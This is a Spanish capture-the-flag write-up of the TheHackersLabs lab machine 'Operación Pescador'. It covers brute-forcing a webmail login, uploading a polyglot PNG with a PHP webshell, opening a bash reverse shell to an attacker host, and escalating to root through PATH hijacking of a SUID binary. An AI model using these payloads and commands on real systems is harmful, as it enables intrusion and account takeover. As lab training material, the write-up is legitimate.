---
title: "Operación Pescador - TheHackersLabs"
date: 2026-12-16
draft: false
slug: "THL-writeup-operacionPescador"
excerpt: "Esta fue una máquina sencilla. Después de analizar los servicios activos, nos dirigimos a la página web activa en el puerto 80, donde logramos aplicar Fuzzing para descubrir una cuenta válida que utilizamos en un login y al cual le aplicamos fuerza bruta. Dentro, vemos que se permite una carga de archivos, la cual logramos aplicar un bypass a su filtro utilizando Magic Bytes + Polyglot File, esto para cargar una webshell de PHP con la que nos mandamos una Reverse Shell y ganamos acceso a la máquina víctima. En la máquina, al enumerar los archivos que tienen permisos SUID, identificamos un binario que, al ver sus permisos y contenido, vemos que es vulnerable a Path Hijacking, siendo esta la forma en la que logramos escalar privilegios y convertirnos en Root."
categories: ["TheHackersLabs", "Easy Machine"]
tags: ["Linux", "SSH", "Virtual Hosting", "BurpSuite", "Fuzzing", "Brute Force", "Polyglot File Bypass", "Magic Bytes Bypass", "PHP Webshell", "Path Hijacking", "Privesc - Path Hijacking", "OSCP Style"]
tools_kali: ["ping", "nmap", "Wappalyzer", "ffuf", "gobuster", "BurpSuite", "touch", "file", "convert", "exiftool", "bash", "nc"]
tools_target: ["sudo", "find", "strings", "bash", "echo", "chmod", "export", "whoami", "id"]
links: [
"https://blog.kulkan.com/a-hands-on-introduction-to-polyglot-files-699885a3e59f",
"https://0xmar.medium.com/upload-bypass-using-magic-bytes-to-execute-php-code-via-polyglot-image-e3f03a1bd3ba"
]
showtoc: true
header:
  teaser: "/assets/images/THL-writeup-operacionPescador/operacionPescador.png"
---

## Recopilación de Información {#Recopilacion}

### Traza ICMP {#Ping}

Vamos a realizar un **ping** para saber si la máquina está activa y en base al TTL veremos qué SO opera en la máquina:
```bash
ping -c 4 192.168.100.25
PING 192.168.100.25 (192.168.100.25) 56(84) bytes of data.
64 bytes from 192.168.100.25: icmp_seq=1 ttl=64 time=1.71 ms
64 bytes from 192.168.100.25: icmp_seq=2 ttl=64 time=0.616 ms
64 bytes from 192.168.100.25: icmp_seq=3 ttl=64 time=0.672 ms
64 bytes from 192.168.100.25: icmp_seq=4 ttl=64 time=0.629 ms

--- 192.168.100.25 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3094ms
rtt min/avg/max/mdev = 0.616/0.905/1.705/0.462 ms
```
Por el TTL sabemos que la máquina usa **Linux**, hagamos los escaneos de puertos y servicios.

### Escaneo de Puertos {#Puertos}

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 192.168.100.25 -oG allPorts
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times may be slower.
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 13:49 -0600
Initiating ARP Ping Scan at 13:49
Scanning 192.168.100.25 [1 port]
Completed ARP Ping Scan at 13:49, 0.04s elapsed (1 total hosts)
Initiating SYN Stealth Scan at 13:49
Scanning 192.168.100.25 [65535 ports]
Discovered open port 80/tcp on 192.168.100.25
Discovered open port 22/tcp on 192.168.100.25
Completed SYN Stealth Scan at 13:50, 15.67s elapsed (65535 total ports)
Nmap scan report for 192.168.100.25
Host is up, received arp-response (0.0012s latency).
Scanned at 2026-12-16 13:49:51 CST for 16s
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 64
MAC Address: XX (Oracle VirtualBox virtual NIC)

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 15.87 seconds
           Raw packets sent: 83432 (3.671MB) | Rcvd: 65536 (2.621MB)
```

| Parámetros | Descripción |
|---|---|
| *-p-*      | Para indicarle un escaneo en todos los puertos. |
| *--open*   | Para indicar que aplique el escaneo en los puertos abiertos. |
| *-sS*      | Para indicar un TCP Syn Port Scan para que nos agilice el escaneo. |
| *--min-rate* | Para indicar una cantidad de envió de paquetes de datos no menor a la que indiquemos (en nuestro caso pedimos 5000). |
| *-vvv*     | Para indicar un triple verbose, un verbose nos muestra lo que vaya obteniendo el escaneo. |
| *-n*       | Para indicar que no se aplique resolución DNS para agilizar el escaneo. |
| *-Pn*      | Para indicar que se omita el descubrimiento de hosts. |
| *-oG*      | Para indicar que el output se guarde en un fichero grepeable. Lo nombre allPorts. |

Solamente se encuentran 2 puertos abiertos, siendo el de nuestro interes el **puerto 80**.

### Escaneo de Servicios {#Servicios}

```bash
nmap -sCV -p 22,80 192.168.100.25 -oN targeted
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 13:51 -0600
Nmap scan report for mail.innovasolutions.thl (192.168.100.25)
Host is up (0.00066s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
| ssh-hostkey: 
|   256 af:79:a1:39:80:45:fb:b7:cb:86:fd:8b:62:69:4a:64 (ECDSA)
|_  256 6d:d4:9d:ac:0b:f0:a1:88:66:b4:ff:f6:42:bb:f2:e5 (ED25519)
80/tcp open  http    Apache httpd 2.4.65
|_http-server-header: Apache/2.4.65 (Debian)
|_http-title: InnovaSolutions Webmail
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
MAC Address: XX (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.70 seconds
```

| Parámetros | Descripción |
|---|---|
| *-sC*      | Para indicar un lanzamiento de scripts básicos de reconocimiento. |
| *-sV*      | Para identificar los servicios/versión que están activos en los puertos que se analicen. |
| *-p*       | Para indicar puertos específicos. |
| *-oN*      | Para indicar que el output se guarde en un fichero. Lo llame targeted. |

Tenemos poca información, pero bastante útil:
* El servicio **SSH** muestra una version desactualizada, lo que puede ayudarnos para buscar alguna vulnerabilidad acorde a esta versión.
* Podemos ver que en el servicio HTTP, se esta utilizando Apache2 y parece tener una página web activa.

Empecemos por analizar primero la página web activa en el **puerto 80**.

## Análisis de Vulnerabilidades {#Analisis}

### Analizando Servicio HTTP {#HTTP}

Entremos:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura1.png">
</p>

Se observan varias cosillas:
* Lo principal es que resuelve un dominio que podemos registrar en el `/etc/hosts`:
```bash
echo "192.168.100.25 mail.innovasolutions.thl" >> /etc/hosts
```

* Lo segundo es un mensaje de advertencia donde se nos dice que se monitorea los intentos de acceso, casi siendo una advertencia para evitar realizar fuerza bruta.
* Vemos que hay una opción en caso de que se nos haya olvidado la contraseña de nuestra cuenta.

Veamos qué nos dice **Wappalizer**:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura2.png">
</p>

Lo importante aquí es el uso de **PHP**, lo que nos puede ayudar a enfocar nuestros ataques en este lenguaje.

Entremos en la opción de `¿Ha olvidado su contraseña?`:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura3.png">
</p>

Después de realizar un intento de recuperación de contraseña, vemos que nos da un mensaje de que la cuenta no es valida.

Esto nos puede ayudar como un filtro para tratar de identificar una cuenta que sí sea válida.

Para identificar esta cuenta aplicaremos **Fuzzing**, pero antes solamente veamos cómo funciona esta página web utilizando **BurpSuite**:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura4.png">
</p>

Observa que después de capturar la petición de resetear la contraseña de un usuario, vemos que necesitamos solo el parámetro `username` para la **petición POST**, pero para que funcione correctamente, igual utilizaremos la cabecera **Content-Type**.

### Fuzzing {#fuzz}

Primero usaremos la herramienta **ffuf**, pero recomiendo que lo ocupes sin la flag `-fs` para que sepas el tamaño de las peticiones que debemos usar para filtrarlas y obtener el resultado que queremos:
```bash
ffuf -w /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt:FUZZ -u http://mail.innovasolutions.thl/forgot_password.php -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=FUZZ' -t 300 -fs 1365

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.3.0
________________________________________________

 :: Method           : POST
 :: URL              : http://mail.innovasolutions.thl/forgot_password.php
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : username=FUZZ
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 300
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 1365
________________________________________________

laptop                  [Status: 200, Size: 1386, Words: 273, Lines: 29, Duration: 1ms]
```

| Parámetros | Descripción |
|---|---|
| *-w*       | Para indicar el diccionario a usar en el fuzzing. |
| *-u*       | Para indicar la URL a utilizar. |
| *-X*	     | Para indicar un método HTTP a utilizar. |
| *-H*	     | Para indicar una cabecera específicar a utilizar. |
| *-d*	     | Para indicar la data a utilizar en la petición POST. |
| *-t*	     | Para indicar la cantidad de hilos a usar. |
| *-fs*	     | Para aplicar un filtro hacia el tamaño de cada petición. |

Ahora probemos con **gobuster**:
```bash
gobuster fuzz -u http://mail.innovasolutions.thl/forgot_password.php -m POST -B 'username=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -w /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt -t 300 --xl 1365
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:              http://mail.innovasolutions.thl/forgot_password.php
[+] Method:           POST
[+] Threads:          300
[+] Wordlist:         /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt
[+] Exclude Length:   1365
[+] User Agent:       gobuster/3.8.2
[+] Timeout:          10s
===============================================================
Starting gobuster in fuzzing mode
===============================================================
[Status=200] [Length=1386] [Word=laptop] http://mail.innovasolutions.thl/forgot_password.php
Progress: 41107 / 8295455 (0.50%)
```

| Parámetros | Descripción |
|---|---|
| *-u*       | Para indicar la URL a utilizar. |
| *-m*	     | Para indicar un método HTTP a utilizar. |
| *-B*	     | Para indicar la data a utilizar en la petición. |
| *-H*	     | Para indicar una cabecera específicar a utilizar. |
| *-w*       | Para indicar el diccionario a usar en el fuzzing. |
| *-t*       | Para indicar la cantidad de hilos a usar. |
| *--xl*     | Para aplicar un filtro hacia el tamaño de cada petición. |

Perfecto, con esto pudimos identificar un usuario que podemos utilizar en el login, pero también comprobamos que no hay una restricción como tal, o no vimos alguna de momento.

Nos falta obtener la contraseña, así que intentemos aplicar **Fuerza Bruta**.

## Explotación de Vulnerabilidades {#Explotacion}

### Aplicando Fuerza Bruta a Login {#FuerzaBruta}

Podemos utilizar los comandos anteriores para aplicar **Fuerza Bruta**, siendo que solo agregaremos la data que se necesita en la petición del login:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura5.png">
</p>

Ahí podemos ver que solo debemos agregar el parámetro password y necesitamos saber el tamaño de las peticiones que debemos filtrar.

Una vez que tengamos ese último dato, hacemos la prueba con **ffuf**:
```bash
ffuf -w /usr/share/wordlists/rockyou.txt:FUZZ -u http://mail.innovasolutions.thl/login.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d 'username=laptop&password=FUZZ' -t 300 -fs 1674

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.3.0
________________________________________________

 :: Method           : POST
 :: URL              : http://mail.innovasolutions.thl/login.php
 :: Wordlist         : FUZZ: /usr/share/wordlists/rockyou.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : username=laptop&password=FUZZ
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 300
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 1674
________________________________________________

juliana                 [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 2ms]
[WARN] Caught keyboard interrupt (Ctrl-C)
```

| Parámetros | Descripción |
|---|---|
| *-w*       | Para indicar el diccionario a usar en el fuzzing. |
| *-u*       | Para indicar la URL a utilizar. |
| *-X*       | Para indicar un método HTTP a utilizar. |
| *-H*       | Para indicar una cabecera específicar a utilizar. |
| *-d*       | Para indicar la data a utilizar en la petición POST. |
| *-t*       | Para indicar la cantidad de hilos a usar. |
| *-fs*      | Para aplicar un filtro hacia el tamaño de cada petición. |

Y ahora con **gobuster**:
```bash
gobuster fuzz -u http://mail.innovasolutions.thl/login.php -m POST -B 'username=laptop&password=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -w /usr/share/wordlists/rockyou.txt -t 300 --xl 1674
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:              http://mail.innovasolutions.thl/login.php
[+] Method:           POST
[+] Threads:          300
[+] Wordlist:         /usr/share/wordlists/rockyou.txt
[+] Exclude Length:   1674
[+] User Agent:       gobuster/3.8.2
[+] Timeout:          10s
===============================================================
Starting gobuster in fuzzing mode
===============================================================
[Status=302] [Length=0] [Word=juliana] http://mail.innovasolutions.thl/login.php [--> dashboard.php]
Progress: 42234 / 8295455 (0.51%)
```

| Parámetros | Descripción |
|---|---|
| *-u*       | Para indicar la URL a utilizar. |
| *-m*       | Para indicar un método HTTP a utilizar. |
| *-B*       | Para indicar la data a utilizar en la petición. |
| *-H*       | Para indicar una cabecera específicar a utilizar. |
| *-w*       | Para indicar el diccionario a usar en el fuzzing. |
| *-t*       | Para indicar la cantidad de hilos a usar. |
| *--xl*     | Para aplicar un filtro hacia el tamaño de cada petición. |

Listo, hemos podido identificar la contraseña del **usuario laptop**, así que probémosla:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura6.png">
</p>

Observa que tenemos la capacidad de cambiar la imagen de nuestro perfil, entonces quizá sea posible cargar una webshell, pero analicemos esta función.

### Aplicando Bypass a Filtro de Carga de Archivos (Magic Bytes + Polyglot Files) {#BypassPolyglotFiles}

Primero probemos la carga de archivos, subiendo un archivo random o que cumpla las características que pide la página.

Creamos un archivo con **touch** y le damos una extensión:
```bash
touch test.png

file test.png
test.png: empty
```

Subámoslo y veamos qué respuesta tenemos:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura7.png">
</p>

Esto es bueno y raro a la vez, pues al subirse nuestro archivo, se le agrega la extensión `.php` y se guarda en la ruta `/uploads`.

Y si revisamos dicho directorio, ahí encontraremos nuestro archivo y uno más:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura8.png">
</p>

Podríamos intentar subir un archivo que contenga una webshell o una **Reverse Shell** de **PHP**, pero al momento de hacerlo, obtendremos este resultado:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura9.png">
</p>

Parece que está analizando el contenido de cada archivo que recibe, entonces, tenemos que encontrar la forma de aplicar un bypass a este filtro, algo que podremos encontrar en los siguientes blogs:
<a href="https://blog.kulkan.com/a-hands-on-introduction-to-polyglot-files-699885a3e59f" target="_blank">A Hands-On Introduction to Polyglot Files</a>
<a href="https://0xmar.medium.com/upload-bypass-using-magic-bytes-to-execute-php-code-via-polyglot-image-e3f03a1bd3ba" target="_blank">Upload Bypass Using Magic Bytes to Execute PHP Code via Polyglot Image</a>

La técnia que ocuparemos se llama **Polyglot Files**:

| **Polyglot Files** |
|:------:|
| *Técnica que consiste en crear un archivo válido bajo dos o más formatos o interpretaciones diferentes. Por ejemplo, un JPEG que también contiene código PHP, buscando superar la validación de imagen y aprovechar una configuración que permita ejecutar PHP.* |

<br>

Esto es bastante similar a lo que es utilizar un **Magic Numbers**, pero con la diferencia de que estamos ocupando ambas, no solo los **Magic Numbers**. Entonces, vamos a crear nuestro archivo malicioso, usando los ejemplos que vienen en ambos blogs.

De forma manual, vamos a crear una imagen utilizando el comando **convert** sobre un archivo vacío, como el que ya habíamos creado antes:
```bash
convert -size 200x200 xc:white test.png

file test.png
test.png: PNG image data, 200 x 200, 1-bit grayscale, non-interlaced
```
Observa que con **file**, reconoce el archivo como un **PNG** por su estructura binaria.

Creamos un archivo que contendrá nuestro payload:
```bash
nano payload.php
<?php system($_GET['cmd']); ?>
```
Esto creará una webshell y nos ayudará a ejecutar comandos desde la página web.

Ahora, vamos a leer ambos archivos y concatenaremos el resultado en un solo archivo:
```bash
cat test.png payload.php > webshell.png

file webshell.png
webshell.png: PNG image data, 200 x 200, 1-bit grayscale, non-interlaced
```
Con esto, ya tenemos nuestro archivo malicioso creado, pero **OJITO**, esto solo se ejecutará si el servidor procesa el archivo como **PHP**, algo que ya vimos que es posible que haga.

Todo esto se pudo hacer de manera más sencilla con la herramienta **exiftool**, pues podemos poner un comentario en una imagen donde dicho comentario tendrá código **PHP**:
```bash
exiftool -Comment='<?php system($_GET["cmd"]); ?>' test.png
    1 image files updated
```

Y al analizar la imagen, podremos visualizar nuestro payload malicioso:
```bash
exiftool test.png
ExifTool Version Number         : 13.55
File Name                       : test.png
...
...
Comment                         : <?php system($_GET["cmd"]); ?>
Image Size                      : 200x200
Megapixels                      : 0.040
```

Ya solamente cargamos nuestra imagen y veremos que es aceptada, por lo que podremos verla en la ruta `/uploads`:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura10.png">
</p>

Agregamos el parámetro `?cmd=` y el comando que queramos ejecutar y veremos que la webshell es funcional y nos permité la ejecución de comandos:

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura11.png">
</p>

Con esto listo, obtengamos una **Reverse Shell**.

Abre un listener con **netcat**:
```bash
nc -nlvp 443
listening on [any] 443 ...
```

Ejecuta el siguiente comando en la webshell:
```bash
bash -c 'bash -i >%26 /dev/tcp/Tu_IP/443 0>%261'
```

<p align="center">
<img src="/assets/images/THL-writeup-operacionPescador/Captura12.png">
</p>

Observa el listener:
```bash
nc -nlvp 443
listening on [any] 443 ...
connect to [Tu_IP] from (UNKNOWN) [192.168.100.25] 60306
bash: cannot set terminal process group (538): Inappropriate ioctl for device
bash: no job control in this shell
bash-5.2$ whoami
whoami
www-data
```
Estamos dentro.

Obtengamos una shell interactiva:
```bash
# Paso 1:
script /dev/null -c bash

# Paso 2:
CTRL + Z

# Paso 3:
stty raw -echo; fg

# Paso 4:
reset -> xterm

# Paso 5:
export TERM=xterm && export SHELL=bash && stty rows 51 columns 189
```
Continuemos.

## Post Explotación {#Post}

### Aplicando Path Hijacking a Binario para Escalar Privilegios {#PathHijacking}

Dentro de la máquina, nuestro usuario no puede hacer nada:
```bash
bash-5.2$ sudo -l
sudo: unable to resolve host TheHackersLabs-OperacionPescador: No address associated with hostname
[sudo] password for www-data: 
sudo: a password is required
```

Pero si revisamos sobre qué archivos tenemos **permisos SUID**, veremos un par que resultan interesantes:
```bash
bash-5.2$ find / -perm -4000 2>/dev/null
/usr/local/bin/get-report
...
...
/usr/bin/bash
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
bash-5.2$ ls -la /usr/local/bin/get-report
-rwsr-xr-x 1 laptop laptop 16072 Nov 18  2025 /usr/local/bin/get-report
```
Si bien podemos acabar la máquina utilizando la **bash** con privilegios (ya que tiene **permisos SUID**), es mejor probar un modo distinto para aprender.

Vemos que existe un binario llamado **get-report**, que al checar sus permisos, cualquiera puede ejecutarlo más no modificarlo:
```bash
bash-5.2$ ls -la /usr/local/bin/get-report
-rwsr-xr-x 1 laptop laptop 16072 Nov 18  2025 /usr/local/bin/get-report
```

Al revisar su contenido con **strings**, veremos que se utiliza la función **system** y que se ejecuta el comando `cat /home/laptop/.report.txt`:
```bash
bash-5.2$ strings /usr/local/bin/get-report
/lib64/ld-linux-x86-64.so.2
system
__libc_start_main
__cxa_finalize
setreuid
geteuid
libc.so.6
GLIBC_2.2.5
GLIBC_2.34
_ITM_deregisterTMCloneTable
__gmon_start__
_ITM_registerTMCloneTable
PTE1
u+UH
cat /home/laptop/.report.txt
;*3$"
GCC: (Debian 12.2.0-14+deb12u1) 12.2.0
...
...
```
La vulnerabilidad aquí es ejecutar un comando como lo es **cat** con una **ruta relativa** (`cat`) y no una **ruta absoluta** (`/bin/cat`), siendo que es vulnerable al ataque **Path Hijacking**.

Para que se entienda mejor este punto, veamos el concepto de **ruta relativa, ruta absoluta y Path Hijacking**:

| **Ruta Relativa** |
|:-----------------:|
| *Es una ubicación expresada en función de un punto de referencia variable — normalmente el directorio de trabajo actual del proceso (cwd), o, en el caso de nombres de comando sin ruta, la variable de entorno $PATH. El sistema debe resolver dónde está realmente el archivo antes de poder acceder a él, y esa resolución puede depender de factores controlables por el usuario que ejecuta el proceso. Como ejemplo, pondríamos solo el nombre de un comando como cat.* |

<br>

| **Ruta Absoluta** |
|:-----------------:|
| *Es la ubicación completa y única de un archivo o directorio dentro del sistema de archivos, especificada desde el directorio raíz (/) hasta el destino final. No depende del directorio de trabajo actual (cwd) del proceso ni de variables de entorno — siempre resuelve exactamente al mismo recurso, sin importar desde dónde se invoque. Un ejemplo puede ser el siguiente: /bin/cat* |

<br>

| **Path Hijacking** |
|:------------------:|
| *Es una técnica de escalada de privilegios (o de ejecución de código) que explota la forma en que los sistemas tipo Unix resuelven comandos invocados sin una ruta absoluta. Ocurre cuando un programa —especialmente uno con privilegios elevados (SUID/SGID) o ejecutado por un proceso con más permisos que el atacante— invoca un comando externo usando únicamente su nombre (ruta relativa), confiando en que el sistema lo resolverá buscándolo en los directorios listados en la variable de entorno $PATH.* |

<br>

Podemos aplicar el **Path Hijacking** suplantando al comando **cat**, pero ojito, el suplantar al comando **cat** lo dejará inutilizable, aunque para este caso contamos con **strings** para poder ver las flags.

Para esto vamos a meter el siguiente comando `/bin/bash -p` dentro de un archivo que llamaremos **cat** y le daremos permisos de ejecución:
```bash
bash-5.2$ echo '/bin/bash -p' > /tmp/cat
bash-5.2$ chmod +x /tmp/cat
bash-5.2$ ls -la
total 3048
drwxrwxrwt  2 root     root        4096 Dec 19 00:52 .
drwxr-xr-x 18 root     root        4096 Oct 16  2024 ..
-rwxr-xr-x  1 www-data www-data      13 Dec 19 00:53 cat
```

Exportamos la ruta `/tmp` (donde guardamos el archivo) a nuestro **PATH**:
```bash
bash-5.2$ export PATH=/tmp:$PATH
```

Y ejecutamos el binario **get-report** con la ruta absoluta:
```bash
bash-5.2$ /usr/local/bin/get-report
bash-5.2# whoami
root
bash-5.2# id
uid=1001(laptop) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)
```
Listo, ya somos **Root**.

Como inutilizamos el comando **cat**, solo usamos el comando **strings** para ver las flags:
```bash
bash-5.2# strings /home/laptop/flag.txt
...
bash-5.2# strings /root/root.txt
...
```
Y con esto, terminamos la máquina.
